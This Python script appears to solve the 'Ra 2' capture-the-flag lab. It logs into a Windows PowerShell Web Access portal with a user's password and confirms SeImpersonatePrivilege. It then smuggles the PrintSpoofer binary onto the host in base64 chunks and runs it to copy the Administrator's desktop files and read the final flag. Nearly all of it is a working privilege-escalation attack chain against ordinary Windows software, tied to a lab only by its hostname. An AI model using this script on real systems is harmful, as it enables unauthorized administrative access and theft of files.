"""Transfere PrintSpoofer e lê a prova final de Ra 2 numa sessão PSWA.

Uso: python3 ra2_pswa.py /caminho/PrintSpoofer64.exe
Antes de executar, resolva fire.windcorp.thm para o IP da sua VM.
"""

import base64
import getpass
import sys
import time
from pathlib import Path

import requests
from bs4 import BeautifulSoup
from urllib3.exceptions import InsecureRequestWarning


if len(sys.argv) != 2:
    raise SystemExit("Uso: python3 ra2_pswa.py PrintSpoofer64.exe")

requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)
password = getpass.getpass("Senha de edwardle: ")
session = requests.Session()
session.verify = False  # Certificado autoassinado da VM do laboratório.
session.trust_env = False
session.headers.update({"Connection": "close"})
response = session.get("https://fire.windcorp.thm/powershell/", timeout=30)
soup = BeautifulSoup(response.text, "html.parser")
form = soup.select_one("form")
if not form:
    raise RuntimeError("Formulário de login não encontrado")

data = {item["name"]: item.get("value", "") for item in form.select("input[name]")}
for item in form.select("select[name]"):
    option = item.select_one("option[selected]") or item.select_one("option")
    data[item["name"]] = option.get("value", "") if option else ""
data.update({
    "ctl00$MainContent$userNameTextBox": "windcorp\\edwardle",
    "ctl00$MainContent$passwordTextBox": password,
    "ctl00$MainContent$connectionTypeSelection": "computer-name",
    "ctl00$MainContent$targetNodeTextBox": "fire.windcorp.thm",
    "ctl00$MainContent$ButtonLogOn": "Sign In",
})
response = session.post(response.url, data=data, timeout=80)
key_item = BeautifulSoup(response.text, "html.parser").select_one("#sessionKey")
if not key_item:
    raise RuntimeError("Login recusado ou limite de sessões atingido")
session_key = key_item["value"]
endpoint = "https://fire.windcorp.thm/powershell/en-US/console.aspx/"
headers = {"Content-Type": "application/json; charset=UTF-8"}


def api(method, payload):
    response = session.post(endpoint + method, json=payload, headers=headers, timeout=60)
    response.raise_for_status()
    result = response.json()
    if "d" not in result:
        raise RuntimeError(str(result)[:300])
    return result["d"]


def run(command, show=False):
    result = api("ExecuteCommand", {"sessionKey": session_key, "command": command})
    values = result.get("Value", [])
    for _ in range(10):
        if any(item.get("MessageType") == 0 for item in values):
            break
        time.sleep(0.5)
        values.extend(api("GetClientMessages", {"sessionKey": session_key}).get("Value", []))
    output = "\n".join(str(item["Value"]) for item in values if "Value" in item)
    if show:
        print(output[:3000], flush=True)
    return output


privileges = run("whoami /priv", show=True)
if "SeImpersonatePrivilege" not in privileges:
    raise RuntimeError("O privilégio necessário não está disponível")

binary = base64.b64encode(Path(sys.argv[1]).read_bytes()).decode()
directory = "C:\\Users\\edwardle.WINDCORP\\Documents"
text_file = directory + "\\ra2-ps.b64"
exe_file = directory + "\\ra2-ps.exe"
for index, offset in enumerate(range(0, len(binary), 3000)):
    verb = "Set-Content" if index == 0 else "Add-Content"
    run(f"{verb} -Path '{text_file}' -Value '{binary[offset:offset + 3000]}'")
    print(f"Bloco {index + 1} enviado", flush=True)

run(
    f"[IO.File]::WriteAllBytes('{exe_file}',"
    f"[Convert]::FromBase64String((Get-Content '{text_file}' -Raw)))"
)
run(
    f"& '{exe_file}' -c "
    "'C:\\Windows\\System32\\cmd.exe /c copy "
    "C:\\Users\\Administrator\\Desktop\\* "
    "C:\\Users\\edwardle.WINDCORP\\Desktop\\'",
    show=True,
)
time.sleep(4)
run("Get-Content 'C:\\Users\\edwardle.WINDCORP\\Desktop\\Flag 3.txt'", show=True)
